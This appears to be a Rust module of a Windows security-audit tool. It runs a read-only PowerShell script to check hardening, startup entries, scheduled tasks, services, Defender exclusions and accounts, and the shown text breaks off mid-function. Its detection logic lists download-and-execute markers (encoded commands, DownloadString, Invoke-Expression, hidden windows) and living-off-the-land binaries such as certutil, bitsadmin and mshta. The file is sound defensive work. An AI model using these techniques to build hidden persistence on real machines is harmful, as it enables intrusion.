//! Contrôles avancés Windows : durcissement, persistance, comptes et réseau. Un second script PowerShell, toujours
//! en lecture seule, répond des lignes `clé=valeur` (une clé peut se répéter, les champs d'une ligne sont séparés par `|`).
//! Une clé absente (droits, fonction non disponible) donne « Non vérifié », jamais « Conforme ».

use super::host::Host;
use super::network;
use super::{Finding, Level};

use multitool_core::i18n::tr;
use multitool_core::tf;

const SCRIPT: &str = r#"# multitool:deep
$ErrorActionPreference = 'SilentlyContinue'
function E($k, $v) { if ($null -ne $v -and "$v" -ne '') { "$k=$v" } }
function R($p, $n) { try { (Get-ItemProperty -Path $p -Name $n -ErrorAction Stop).$n } catch { $null } }
E 'smartscreen' (R 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer' 'SmartScreenEnabled')
E 'lsa.ppl' (R 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa' 'RunAsPPL')
E 'wdigest' (R 'HKLM:\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' 'UseLogonCredential')
$dg = (Get-CimInstance -Namespace root\Microsoft\Windows\DeviceGuard -ClassName Win32_DeviceGuard).SecurityServicesRunning
if ($null -ne $dg) { E 'credguard' $(if ($dg -contains 1) { '1' } else { '0' }) }
foreach ($app in 'Word', 'Excel') { E "office.vba.$app" (R "HKCU:\Software\Microsoft\Office\16.0\$app\Security" 'VBAWarnings') }
E 'psv2' (Get-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root).State
E 'ps.sbl' (R 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' 'EnableScriptBlockLogging')
E 'smb.sign' (Get-SmbServerConfiguration).RequireSecuritySignature
$l = R 'HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\DNSClient' 'EnableMulticast'
E 'llmnr' $(if ($null -eq $l) { 'default' } else { $l })
E 'netbios.on' @(Get-CimInstance Win32_NetworkAdapterConfiguration -Filter 'IPEnabled=true' | Where-Object { $_.TcpipNetbiosOptions -ne 2 }).Count
E 'eventlog' (Get-Service EventLog).Status
foreach ($p in 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run', 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce', 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run', 'HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce') {
  $k = Get-Item $p
  if ($k) { foreach ($n in $k.GetValueNames()) { if ($n) { "autorun=$($p.Substring(0,4))|$n|$($k.GetValue($n))" } } }
}
Get-ScheduledTask | Where-Object { $_.State -ne 'Disabled' -and $_.TaskPath -notlike '\Microsoft\*' } | Select-Object -First 60 | ForEach-Object { $a = $_.Actions | Select-Object -First 1; "task=$($_.TaskPath)$($_.TaskName)|$($a.Execute) $($a.Arguments)" }
Get-CimInstance Win32_Service | Where-Object { $_.PathName -and $_.PathName -notmatch '(?i)\\Windows\\|\\Program Files' } | Select-Object -First 60 | ForEach-Object { "service=$($_.Name)|$($_.PathName)|$($_.StartMode)|$($_.State)" }
foreach ($d in "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup", "$env:ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp") { Get-ChildItem $d -File -Force | Where-Object { $_.Name -ne 'desktop.ini' } | ForEach-Object { "startup=$($_.FullName)" } }
$ext = '*.exe', '*.dll', '*.scr', '*.bat', '*.cmd', '*.ps1', '*.vbs', '*.js', '*.hta', '*.jar'
foreach ($d in $env:TEMP, $env:APPDATA, 'C:\Users\Public') { if ($d) { Get-ChildItem -Path $d -Include $ext -Recurse -Depth 1 -File -Force | Select-Object -First 25 | ForEach-Object { "odd=$($_.FullName)|$($_.Length)" } } }
$roots = @{ Chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Extensions"; Edge = "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Extensions" }
foreach ($b in $roots.Keys) { Get-ChildItem $roots[$b] -Directory | ForEach-Object { $id = $_.Name; $m = Get-ChildItem $_.FullName -Directory | Sort-Object Name -Descending | Select-Object -First 1; if ($m) { $j = Get-Content (Join-Path $m.FullName 'manifest.json') -Raw | ConvertFrom-Json; $perm = (@($j.permissions) + @($j.host_permissions)) -join ','; "ext=$b|$id|$($j.name)|$perm" } } }
$mp = Get-MpPreference
foreach ($x in @($mp.ExclusionPath) + @($mp.ExclusionProcess) + @($mp.ExclusionExtension)) { if ($x -and $x -notmatch 'N/A') { "excl=$x" } }
Get-CimInstance -Namespace root\subscription -ClassName __EventConsumer | Where-Object { $_.Name -ne 'SCM Event Log Consumer' } | ForEach-Object { "wmi=$($_.CimClass.CimClassName)|$($_.Name)" }
Get-LocalGroupMember -SID 'S-1-5-32-544' | ForEach-Object { "admin=$($_.Name)|$($_.ObjectClass)|$($_.PrincipalSource)" }
Get-LocalUser | Where-Object Enabled | ForEach-Object { if ($_.PasswordRequired -eq $false) { "nopwd=$($_.Name)" }; if ($null -eq $_.PasswordExpires -and $_.PasswordRequired) { "pwdnever=$($_.Name)" } }
Get-SmbShare | Where-Object { -not $_.Special } | ForEach-Object { $c = (Get-SmbShareAccess -Name $_.Name | Where-Object { $_.AccountName -match 'Everyone|Tout le monde|ANONYMOUS|Anonyme' -and $_.AccessRight -eq 'Full' } | Measure-Object).Count; "share=$($_.Name)|$($_.Path)|$c" }
Get-NetTCPConnection -State Listen | Where-Object { $_.LocalAddress -in '0.0.0.0', '::' } | ForEach-Object { $n = (Get-Process -Id $_.OwningProcess).ProcessName; "listen=$($_.LocalPort)|$n" } | Sort-Object -Unique
$names = (netsh wlan show profiles) | ForEach-Object { if ($_ -match '^\s+[^:]+:\s*(.+?)\s*$') { $Matches[1] } }
foreach ($n in $names | Select-Object -First 30) { $t = (netsh wlan show profile name="$n") -join ' '; "wifi=$n|$t" }
$ps = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings'
E 'proxy.on' (R $ps 'ProxyEnable')
E 'proxy.server' (R $ps 'ProxyServer')
E 'proxy.pac' (R $ps 'AutoConfigURL')
Get-DnsClientServerAddress -AddressFamily IPv4 | Where-Object { $_.ServerAddresses } | ForEach-Object { "dns=$($_.InterfaceAlias)|$($_.ServerAddresses -join ',')" }
"#;

/// Contrôles approfondis de Windows : un seul script PowerShell collecte les informations, puis `evaluate` les analyse (sans droits administrateur, ce qui est illisible est signalé comme indisponible).
pub fn checks(host: &dyn Host) -> Vec<Finding> {
    let Some(output) = host.run("powershell", &["-NoProfile", "-NonInteractive", "-Command", SCRIPT]) else {
        return vec![Finding::unknown(
            tr("Contrôles avancés de Windows", "Advanced Windows checks"),
            tr("PowerShell n'a pas répondu : durcissement, persistance, comptes et réseau n'ont pas pu être contrôlés.", "PowerShell did not answer: hardening, persistence, accounts and network could not be checked."),
        )];
    };
    evaluate(&parse(&output))
}

type Lines = Vec<(String, String)>;

/// Découpe la sortie du script en paires `clé = valeur` (une par ligne).
fn parse(text: &str) -> Lines {
    text.lines().filter_map(|l| l.trim().split_once('=')).map(|(k, v)| (k.trim().to_string(), v.trim().to_string())).collect()
}

/// Première valeur associée à une clé, si elle existe.
fn one<'a>(v: &'a Lines, key: &str) -> Option<&'a str> {
    v.iter().find(|(k, _)| k == key).map(|(_, x)| x.as_str())
}

/// Toutes les valeurs d'une clé, chacune découpée en champs séparés par `|`.
fn all<'a>(v: &'a Lines, key: &str) -> Vec<Vec<&'a str>> {
    v.iter().filter(|(k, _)| k == key).map(|(_, x)| x.split('|').collect()).collect()
}

/// Texte en minuscules, pour comparer sans tenir compte de la casse.
fn lower(s: &str) -> String {
    s.to_lowercase()
}

/// Dossier où un programme n'a rien à faire (temporaires, public, profil itinérant).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum OddFolder {
    Temporary,
    Public,
    Roaming,
}

impl OddFolder {
    /// Nom du dossier tel qu'il est affiché (suit la langue courante).
    fn label(self) -> &'static str {
        match self {
            OddFolder::Temporary => tr("dossier temporaire", "temporary folder"),
            OddFolder::Public => tr("dossier public", "public folder"),
            OddFolder::Roaming => "AppData\\Roaming",
        }
    }
}

fn odd_folder(path: &str) -> Option<OddFolder> {
    let l = lower(path).replace('/', "\\");
    if l.contains("\\temp\\") || l.contains("\\tmp\\") {
        Some(OddFolder::Temporary)
    } else if l.contains("\\users\\public\\") {
        Some(OddFolder::Public)
    } else if l.contains("\\appdata\\roaming\\") {
        Some(OddFolder::Roaming)
    } else {
        None
    }
}

/// Vrai si le chemin se termine par une extension de programme ou de script (.exe, .dll, .bat, .ps1…).
fn is_script_or_program(path: &str) -> bool {
    let l = lower(path);
    [".exe", ".dll", ".scr", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".hta", ".jar"].iter().any(|e| l.ends_with(e))
}

const SHELLS: &[&str] = &["powershell", "pwsh", "cmd.exe", "cmd /c", "wscript", "cscript", "mshta", "rundll32", "regsvr32", "bitsadmin", "certutil", "curl ", "wmic", "msiexec"];

/// Reconnaît une commande qui télécharge, décode ou cache son exécution, et décrit pourquoi elle est suspecte.
fn suspicious_command(cmd: &str) -> Option<String> {
    let l = lower(cmd);
    if l.contains("-enc") || l.contains("frombase64") || l.contains("downloadstring") || l.contains("-windowstyle hidden") || l.contains("-w hidden") || l.contains("iex ") || l.contains("invoke-expression") || l.contains("http://") || l.contains("https://") && SHELLS.iter().any(|s| l.contains(s)) {
        return Some(tr("commande qui télécharge, décode ou cache son exécution", "command that downloads, decodes or hides its execution").into());
    }
    if let Some(f) = odd_folder(cmd) {
        let f = f.label();
        return Some(tf!("programme lancé depuis {f}", "program launched from {f}"));
    }
    if SHELLS.iter().any(|s| l.contains(s)) && (l.contains("\\users\\") || l.contains("%appdata%") || l.contains("%temp%")) {
        return Some(tr("interpréteur de commandes pointant vers votre profil", "command shell pointing to your profile").into());
    }
    None
}

/// Énumère au plus `max` éléments séparés par des virgules, suivis de « … » s'il y en a d'autres.
fn list(items: &[String], max: usize) -> String {
    let mut s: Vec<&str> = items.iter().take(max).map(String::as_str).collect();
    if items.len() > max {
        s.push("…");
    }
    s.join(tr(" ; ", "; "))
}

/// Raccourcit un texte à 90 caractères pour l'affichage.
fn cut(s: &str) -> String {
    if s.chars().count() > 90 {
        format!("{}…", s.chars().take(90).collect::<String>())
    } else {
        s.to_string()
    }
}

/// Transforme les informations collectées en constats : durcissement, persistance, comptes et exposition.
fn evaluate(v: &Lines) -> Vec<Finding> {
    let mut out = Vec::new();
    hardening(v, &mut out);
    persistence(v, &mut out);
    accounts(v, &mut out);
    exposure(v, &mut out);
    out
}

/// Constats sur le durcissement du système : SmartScreen, LSA, WDigest, Credential Guard, PowerShell 2.0 et journalisation, LLMNR, NetBIOS, signature SMB, journal des événements.
fn hardening(v: &Lines, out: &mut Vec<Finding>) {
    let on = |k: &str| one(v, k).map(|s| matches!(lower(s).as_str(), "1" | "2" | "true" | "on" | "enabled" | "warn" | "block"));
    let unknown = |t: &str| Finding::unknown(t, tr("Information indisponible (droits ou fonction absente).", "Information unavailable (rights or missing feature)."));
    // SmartScreen
    out.push(match one(v, "smartscreen").map(lower).as_deref() {
        Some("off") => Finding::new(Level::Medium, tr("SmartScreen", "SmartScreen"), tr("SmartScreen est désactivé : Windows ne vous avertit plus avant d'exécuter un programme téléchargé inconnu ou réputé dangereux.", "SmartScreen is turned off: Windows no longer warns you before running an unknown or known-dangerous downloaded program."), tr("Sécurité Windows > Contrôle des applications et du navigateur > Protection basée sur la réputation > activez SmartScreen.", "Windows Security > App & browser control > Reputation-based protection > turn on SmartScreen.")),
        Some(_) => Finding::ok(tr("SmartScreen", "SmartScreen"), tr("SmartScreen est actif.", "SmartScreen is on.")),
        None => unknown(tr("SmartScreen", "SmartScreen")),
    });
    // LSA
    out.push(match on("lsa.ppl") {
        Some(false) => Finding::new(Level::Medium, tr("Protection de l'autorité de sécurité locale (LSA)", "Local Security Authority (LSA) protection"), tr("LSA n'est pas protégé : un logiciel malveillant peut lire les mots de passe en mémoire (outils type Mimikatz).", "LSA is not protected: malware can read passwords in memory (Mimikatz-type tools)."), tr("Sécurité Windows > Sécurité de l'appareil > Isolation du noyau > activez la « Protection de l'autorité de sécurité locale » et redémarrez.", "Windows Security > Device security > Core isolation > turn on “Local Security Authority protection” and restart.")),
        Some(true) => Finding::ok(tr("Protection de l'autorité de sécurité locale (LSA)", "Local Security Authority (LSA) protection"), tr("Protection active.", "Protection is on.")),
        None => Finding::new(Level::Medium, tr("Protection de l'autorité de sécurité locale (LSA)", "Local Security Authority (LSA) protection"), tr("Le réglage RunAsPPL n'est pas défini : LSA n'est pas protégé.", "The RunAsPPL setting is not defined: LSA is not protected."), tr("Sécurité Windows > Sécurité de l'appareil > Isolation du noyau > activez la « Protection de l'autorité de sécurité locale » et redémarrez.", "Windows Security > Device security > Core isolation > turn on “Local Security Authority protection” and restart.")),
    });
    // WDigest
    if on("wdigest") == Some(true) {
        out.push(Finding::new(Level::Critical, tr("WDigest : mots de passe en clair en mémoire", "WDigest: clear-text passwords in memory"), tr("UseLogonCredential=1 : Windows garde votre mot de passe en clair en mémoire, ce qui le livre à tout outil de vol d'identifiants. Ce réglage est souvent posé par des attaquants.", "UseLogonCredential=1: Windows keeps your password in clear text in memory, handing it to any credential-stealing tool. This setting is often set by attackers."), tr("Regedit : HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest > UseLogonCredential = 0 (ou supprimez la valeur), puis changez vos mots de passe : ils ont pu être volés.", "Regedit: HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest > UseLogonCredential = 0 (or delete the value), then change your passwords: they may have been stolen.")));
    } else if one(v, "wdigest").is_some() {
        out.push(Finding::ok("WDigest", tr("Mots de passe non conservés en clair.", "Passwords are not kept in clear text.")));
    }
    // Credential Guard
    out.push(match on("credguard") {
        Some(true) => Finding::ok(tr("Credential Guard", "Credential Guard"), tr("Credential Guard est actif.", "Credential Guard is on.")),
        Some(false) => Finding::new(Level::Low, tr("Credential Guard", "Credential Guard"), tr("Credential Guard n'est pas actif : les secrets d'ouverture de session ne sont pas isolés. Il n'existe que sur les éditions Entreprise et Éducation.", "Credential Guard is not on: sign-in secrets are not isolated. It only exists on Enterprise and Education editions."), tr("Si votre édition le permet : Sécurité de l'appareil > Isolation du noyau, ou stratégie de groupe « Activer la sécurité basée sur la virtualisation ».", "If your edition allows it: Device security > Core isolation, or the group policy “Turn On Virtualization Based Security”.")),
        None => unknown(tr("Credential Guard", "Credential Guard")),
    });
    // Macros Office
    for app in ["Word", "Excel"] {
        let key = format!("office.vba.{app}");
        match one(v, &key) {
            Some("1") => out.push(Finding::new(Level::High, &tf!("Macros {app} : toutes autorisées", "{app} macros: all allowed"), &tf!("{app} exécute toutes les macros sans avertissement : c'est la porte d'entrée des documents piégés.", "{app} runs all macros without warning: this is the entry point of booby-trapped documents."), &tf!("{app} > Fichier > Options > Centre de gestion de la confidentialité > Paramètres des macros > « Désactiver toutes les macros avec notification » (ou sans notification).", "{app} > File > Options > Trust Center > Macro Settings > “Disable all macros with notification” (or without notification)."))),
            Some(_) => out.push(Finding::ok(&tf!("Macros {app}", "{app} macros"), tr("Les macros demandent une autorisation ou sont bloquées.", "Macros ask for permission or are blocked."))),
            None => {}
        }
    }
    // PowerShell v2, journalisation
    out.push(match one(v, "psv2").map(lower).as_deref() {
        Some("enabled") => Finding::new(Level::Medium, tr("PowerShell 2.0 activé", "PowerShell 2.0 enabled"), tr("L'ancienne version de PowerShell permet de contourner la journalisation et les protections modernes (AMSI).", "The old version of PowerShell makes it possible to bypass logging and modern protections (AMSI)."), tr("PowerShell (administrateur) : Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root", "PowerShell (administrator): Disable-WindowsOptionalFeature -Online -FeatureName MicrosoftWindowsPowerShellV2Root")),
        Some(_) => Finding::ok(tr("PowerShell 2.0", "PowerShell 2.0"), tr("Désactivé.", "Disabled.")),
        None => unknown(tr("PowerShell 2.0", "PowerShell 2.0")),
    });
    out.push(if one(v, "ps.sbl") == Some("1") {
        Finding::ok(tr("Journalisation des scripts PowerShell", "PowerShell script logging"), tr("Activée.", "Enabled."))
    } else {
        Finding::new(Level::Low, tr("Journalisation des scripts PowerShell", "PowerShell script logging"), tr("Les scripts PowerShell exécutés ne sont pas enregistrés : en cas d'attaque, il serait impossible de savoir ce qui a été lancé.", "The PowerShell scripts that are run are not recorded: in an attack, it would be impossible to know what was launched."), tr("Stratégie de groupe > Modèles d'administration > Composants Windows > Windows PowerShell > « Activer la journalisation de blocs de script PowerShell ».", "Group Policy > Administrative Templates > Windows Components > Windows PowerShell > “Turn on PowerShell Script Block Logging”."))
    });
    out.push(match on("smb.sign") {
        Some(false) => Finding::new(Level::Medium, tr("Signature SMB non exigée", "SMB signing not required"), tr("Les partages de ce poste acceptent des connexions non signées : un intrus sur le réseau peut s'interposer (attaque par relais).", "The shares of this computer accept unsigned connections: an intruder on the network can get in between (relay attack)."), tr("PowerShell (administrateur) : Set-SmbServerConfiguration -RequireSecuritySignature $true", "PowerShell (administrator): Set-SmbServerConfiguration -RequireSecuritySignature $true")),
        Some(true) => Finding::ok(tr("Signature SMB", "SMB signing"), tr("Exigée.", "Required.")),
        None => unknown(tr("Signature SMB", "SMB signing")),
    });
    out.push(match one(v, "llmnr") {
        Some("0") => Finding::ok("LLMNR", tr("Désactivé.", "Disabled.")),
        Some(_) => Finding::new(Level::Low, tr("LLMNR actif", "LLMNR enabled"), tr("Ce protocole de résolution de noms local peut être usurpé par un intrus du réseau pour capter des identifiants.", "This local name resolution protocol can be spoofed by an intruder on the network to capture credentials."), tr("Stratégie de groupe > Modèles d'administration > Réseau > Client DNS > « Désactiver la résolution de noms multidiffusion » = Activé.", "Group Policy > Administrative Templates > Network > DNS Client > “Turn off multicast name resolution” = Enabled.")),
        None => unknown("LLMNR"),
    });
    out.push(match one(v, "netbios.on").and_then(|s| s.parse::<u32>().ok()) {
        Some(0) => Finding::ok(tr("NetBIOS sur TCP/IP", "NetBIOS over TCP/IP"), tr("Désactivé sur toutes les cartes.", "Disabled on all adapters.")),
        Some(n) => Finding::new(Level::Low, tr("NetBIOS sur TCP/IP actif", "NetBIOS over TCP/IP enabled"), &tf!("{n} carte(s) réseau utilisent encore NetBIOS, vieux protocole facile à usurper.", "{n} network adapter(s) still use NetBIOS, an old protocol that is easy to spoof."), tr("Propriétés de la carte réseau > IPv4 > Avancé > WINS > « Désactiver NetBIOS sur TCP/IP ».", "Network adapter properties > IPv4 > Advanced > WINS > “Disable NetBIOS over TCP/IP”.")),
        None => unknown(tr("NetBIOS sur TCP/IP", "NetBIOS over TCP/IP")),
    });
    out.push(match one(v, "eventlog").map(lower).as_deref() {
        Some("running") => Finding::ok(tr("Journal des événements", "Event log"), tr("Le service est en cours d'exécution.", "The service is running.")),
        Some(s) => Finding::new(Level::High, tr("Journal des événements arrêté", "Event log stopped"), &tf!("Le service Journal d'événements est « {s} » : plus aucune trace des actions du système n'est conservée.", "The Event Log service is “{s}”: no trace of system actions is kept any more."), tr("Services (services.msc) > Journal d'événements Windows > Démarrer, type de démarrage Automatique.", "Services (services.msc) > Windows Event Log > Start, startup type Automatic.")),
        None => unknown(tr("Journal des événements", "Event log")),
    });
}

/// Cherche les traces de persistance : programmes au démarrage, tâches planifiées, services hors dossiers système, abonnements WMI, extensions de navigateur et exclusions de l'antivirus.
fn persistence(v: &Lines, out: &mut Vec<Finding>) {
    // Démarrage automatique (clés Run, dossier Démarrage)
    let mut bad = Vec::new();
    let mut count = 0;
    for f in all(v, "autorun") {
        count += 1;
        let (name, cmd) = (f.get(1).copied().unwrap_or(""), f.get(2..).map(|r| r.join("|")).unwrap_or_default());
        if let Some(why) = suspicious_command(&cmd) {
            bad.push(format!("{name} → {} ({why})", cut(&cmd)));
        }
    }
    for f in all(v, "startup") {
        count += 1;
        if let Some(p) = f.first() {
            if suspicious_command(p).is_some() || is_script_or_program(p) && !lower(p).ends_with(".lnk") {
                bad.push(tf!("dossier Démarrage : {}", "Startup folder: {}", cut(p)));
            }
        }
    }
    out.push(if bad.is_empty() {
        Finding::ok(tr("Programmes lancés au démarrage", "Programs launched at startup"), &tf!("{count} entrée(s), aucune ne ressemble à une technique de logiciel malveillant.", "{count} entries, none looks like a malware technique."))
    } else {
        Finding::new(Level::High, tr("Programmes suspects lancés au démarrage", "Suspicious programs launched at startup"), &tf!("{} entrée(s) à examiner : {}.", "{} entries to examine: {}.", bad.len(), list(&bad, 4)), tr("Vérifiez chaque entrée (Gestionnaire des tâches > Démarrage, ou Autoruns de Microsoft). Désactivez celles que vous ne connaissez pas, puis lancez un scan antivirus complet.", "Check each entry (Task Manager > Startup, or Microsoft Autoruns). Disable those you do not know, then run a full antivirus scan."))
    });
    // Tâches planifiées
    let tasks: Vec<String> = all(v, "task").iter().filter_map(|f| { let cmd = f.get(1).copied().unwrap_or(""); suspicious_command(cmd).map(|why| format!("{} → {} ({why})", f[0], cut(cmd.trim()))) }).collect();
    out.push(if tasks.is_empty() {
        Finding::ok(tr("Tâches planifiées", "Scheduled tasks"), tr("Aucune tâche tierce ne ressemble à une technique de logiciel malveillant.", "No third-party task looks like a malware technique."))
    } else {
        Finding::new(Level::High, tr("Tâches planifiées suspectes", "Suspicious scheduled tasks"), &tf!("{} tâche(s) : {}.", "{} task(s): {}.", tasks.len(), list(&tasks, 4)), tr("Planificateur de tâches (taskschd.msc) : ouvrez la tâche, lisez son action, et supprimez-la si vous ne la reconnaissez pas.", "Task Scheduler (taskschd.msc): open the task, read its action, and delete it if you do not recognise it."))
    });
    // Services hors dossiers Windows / Program Files
    let services: Vec<String> = all(v, "service").iter().filter(|f| lower(f.get(3).copied().unwrap_or("")) == "running" || lower(f.get(2).copied().unwrap_or("")) == "auto").filter_map(|f| { let path = f.get(1).copied().unwrap_or(""); let why = suspicious_command(path).or_else(|| (!path.starts_with('"') && path.contains(' ') && !lower(path).ends_with(".exe") && lower(path).contains(".exe ")).then(|| tr("chemin avec espaces sans guillemets", "path with spaces and no quotes").to_string())); why.map(|w| format!("{} → {} ({w})", f[0], cut(path))) }).collect();
    out.push(if services.is_empty() {
        Finding::ok(tr("Services hors dossiers système", "Services outside system folders"), tr("Aucun service ne démarre depuis un emplacement douteux.", "No service starts from a dubious location."))
    } else {
        Finding::new(Level::High, tr("Services dans des emplacements douteux", "Services in dubious locations"), &tf!("{} service(s) : {}.", "{} service(s): {}.", services.len(), list(&services, 4)), tr("Services (services.msc) : vérifiez l'éditeur du service ; désinstallez le logiciel ou supprimez le service (sc delete <nom>, en administrateur) si vous ne le connaissez pas.", "Services (services.msc): check the service's publisher; uninstall the software or delete the service (sc delete <name>, as administrator) if you do not know it."))
    });
    // Exécutables dans des dossiers inhabituels
    let mut strong = Vec::new();
    let mut weak = Vec::new();
    for f in all(v, "odd") {
        let Some(path) = f.first() else { continue };
        let kind = odd_folder(path);
        let stem = path.rsplit('\\').next().unwrap_or(path);
        let double = stem.split('.').count() >= 3 && [".pdf.", ".doc.", ".docx.", ".jpg.", ".png.", ".txt.", ".xls."].iter().any(|d| lower(stem).contains(d));
        let runnable = [".exe", ".scr", ".hta", ".vbs", ".bat", ".cmd", ".ps1", ".js"].iter().any(|e| lower(stem).ends_with(e));
        if double {
            strong.push(format!("{} (double extension)", cut(path)));
        } else if matches!(kind, Some(OddFolder::Temporary | OddFolder::Public)) && runnable {
            weak.push(cut(path));
        }
    }
    if !strong.is_empty() {
        out.push(Finding::new(Level::High, tr("Programmes dans des dossiers inhabituels", "Programs in unusual folders"), &tf!("{} programme(s) déguisés ou lancés depuis un dossier temporaire : {}.", "{} program(s) disguised or launched from a temporary folder: {}.", strong.len(), list(&strong, 4)), tr("Analysez chaque fichier avec le « Vérificateur de fichiers » de Multitool avant toute ouverture, puis supprimez ceux que vous ne reconnaissez pas.", "Analyse each file with Multitool's “File scanner” before opening it, then delete those you do not recognise.")));
    } else if !weak.is_empty() {
        out.push(Finding::new(Level::Low, tr("Programmes dans des dossiers temporaires ou publics", "Programs in temporary or public folders"), &tf!("{} fichier(s) exécutable(s) ou script(s) : {}. Les installateurs en laissent souvent, mais les logiciels malveillants aussi.", "{} executable file(s) or script(s): {}. Installers often leave some, but so does malware.", weak.len(), list(&weak, 4)), tr("Analysez-les avec le « Vérificateur de fichiers » de Multitool et supprimez ceux dont vous ne connaissez pas l'origine.", "Analyse them with Multitool's “File scanner” and delete those whose origin you do not know.")));
    } else if !all(v, "odd").is_empty() || one(v, "smartscreen").is_some() {
        out.push(Finding::ok(tr("Programmes dans les dossiers temporaires", "Programs in temporary folders"), tr("Rien d'inhabituel.", "Nothing unusual.")));
    }
    // Exclusions Defender
    let excl: Vec<&str> = all(v, "excl").iter().filter_map(|f| f.first().copied()).collect();
    if !excl.is_empty() {
        let risky: Vec<String> = excl.iter().filter(|e| { let l = lower(e); odd_folder(&format!("{l}\\")).is_some() || l.contains("\\downloads") || l.contains("\\users\\") || l.len() <= 3 || matches!(l.trim_start_matches('.'), "exe" | "dll" | "ps1" | "bat" | "js" | "vbs") }).map(|s| s.to_string()).collect();
        out.push(if risky.is_empty() {
            Finding::new(Level::Low, tr("Exclusions de l'antivirus", "Antivirus exclusions"), &tf!("{} exclusion(s) Defender : {}. Ce qui s'y trouve n'est jamais analysé.", "{} Defender exclusion(s): {}. Whatever is in there is never scanned.", excl.len(), excl.iter().take(4).copied().collect::<Vec<_>>().join(tr(" ; ", "; "))), tr("Vérifiez que vous les avez ajoutées vous-même (Sécurité Windows > Protection contre les virus et menaces > Exclusions).", "Check that you added them yourself (Windows Security > Virus & threat protection > Exclusions)."))
        } else {
            Finding::new(Level::High, tr("Exclusions de l'antivirus dangereuses", "Dangerous antivirus exclusions"), &tf!("Defender n'analyse pas : {}. Les logiciels malveillants ajoutent ce genre d'exclusion pour se cacher.", "Defender does not scan: {}. Malware adds this kind of exclusion to hide.", risky.join(tr(" ; ", "; "))), tr("Sécurité Windows > Protection contre les virus et menaces > Gérer les paramètres > Exclusions : supprimez celles que vous ne reconnaissez pas, puis lancez un scan complet.", "Windows Security > Virus & threat protection > Manage settings > Exclusions: delete those you do not recognise, then run a full scan."))
        });
    }
    // WMI
    let wmi: Vec<String> = all(v, "wmi").iter().map(|f| f.join(" / ")).collect();
    if !wmi.is_empty() {
        out.push(Finding::new(Level::High, tr("Abonnements WMI permanents", "Permanent WMI subscriptions"), &tf!("{} abonnement(s) WMI : {}. Cette technique discrète permet à un programme de se relancer sans clé de démarrage visible.", "{} WMI subscription(s): {}. This discreet technique lets a program relaunch itself without a visible startup key.", wmi.len(), list(&wmi, 4)), tr("Si vous ne les avez pas créés (rare), faites analyser la machine ; supprimez-les avec Get-CimInstance -Namespace root\\subscription -ClassName __EventConsumer | Remove-CimInstance (administrateur).", "If you did not create them (rare), have the machine analysed; delete them with Get-CimInstance -Namespace root\\subscription -ClassName __EventConsumer | Remove-CimInstance (administrator).")));
    } else if one(v, "smartscreen").is_some() {
        out.push(Finding::ok(tr("Abonnements WMI permanents", "Permanent WMI subscriptions"), tr("Aucun.", "None.")));
    }
    // Extensions de navigateur
    let mut broad = Vec::new();
    let mut total = 0;
    for f in all(v, "ext") {
        total += 1;
        let perms = lower(f.get(3).copied().unwrap_or(""));
        let wide = perms.contains("<all_urls>") || perms.contains("*://*/*") || perms.contains("http://*/*") || perms.contains("https://*/*");
        let reads = ["cookies", "webrequest", "history", "tabs", "clipboardread", "nativemessaging", "debugger", "proxy"].iter().filter(|p| perms.contains(*p)).count();
        if wide && reads >= 2 || perms.contains("nativemessaging") || perms.contains("debugger") {
            let name = f.get(2).copied().filter(|n| !n.starts_with("__MSG")).unwrap_or(tr("(nom localisé)", "(localised name)"));
            broad.push(format!("{} [{}] {}", name, f.first().copied().unwrap_or(""), f.get(1).copied().unwrap_or("")));
        }
    }
    if !broad.is_empty() {
        out.push(Finding::new(Level::Low, tr("Extensions de navigateur très permissives", "Overly permissive browser extensions"), &tf!("{} extension(s) sur {total} lisent toutes les pages ou vos cookies : {}.", "{} extension(s) out of {total} read all pages or your cookies: {}.", broad.len(), list(&broad, 4)), tr("Ouvrez chrome://extensions ou edge://extensions, et supprimez celles que vous n'utilisez plus ou dont l'éditeur est inconnu.", "Open chrome://extensions or edge://extensions, and remove those you no longer use or whose publisher is unknown.")));
    } else if total > 0 {
        out.push(Finding::ok(tr("Extensions de navigateur", "Browser extensions"), &tf!("{total} extension(s), aucune n'a un accès démesuré.", "{total} extension(s), none has excessive access.")));
    }
}

/// Constats sur les comptes : nombre d'administrateurs locaux, comptes sans mot de passe obligatoire ou dont il n'expire jamais.
fn accounts(v: &Lines, out: &mut Vec<Finding>) {
    let admins = all(v, "admin");
    if admins.is_empty() {
        out.push(Finding::unknown(tr("Administrateurs locaux", "Local administrators"), tr("Liste indisponible.", "List unavailable.")));
    } else {
        let names: Vec<String> = admins.iter().map(|f| f[0].to_string()).collect();
        out.push(if admins.len() > 2 {
            Finding::new(Level::Medium, tr("Nombreux administrateurs locaux", "Many local administrators"), &tf!("{} comptes ont les droits administrateur : {}. Chacun est une porte d'entrée.", "{} accounts have administrator rights: {}. Each one is a way in.", admins.len(), names.join(", ")), tr("Utilisez un compte standard au quotidien : Paramètres > Comptes > Autres utilisateurs > Modifier le type de compte, pour tous sauf un.", "Use a standard account day to day: Settings > Accounts > Other users > Change account type, for all but one."))
        } else {
            Finding::ok(tr("Administrateurs locaux", "Local administrators"), &tf!("{} compte(s) : {}.", "{} account(s): {}.", admins.len(), names.join(", ")))
        });
    }
    let nopwd: Vec<&str> = all(v, "nopwd").iter().filter_map(|f| f.first().copied()).collect();
    if !nopwd.is_empty() {
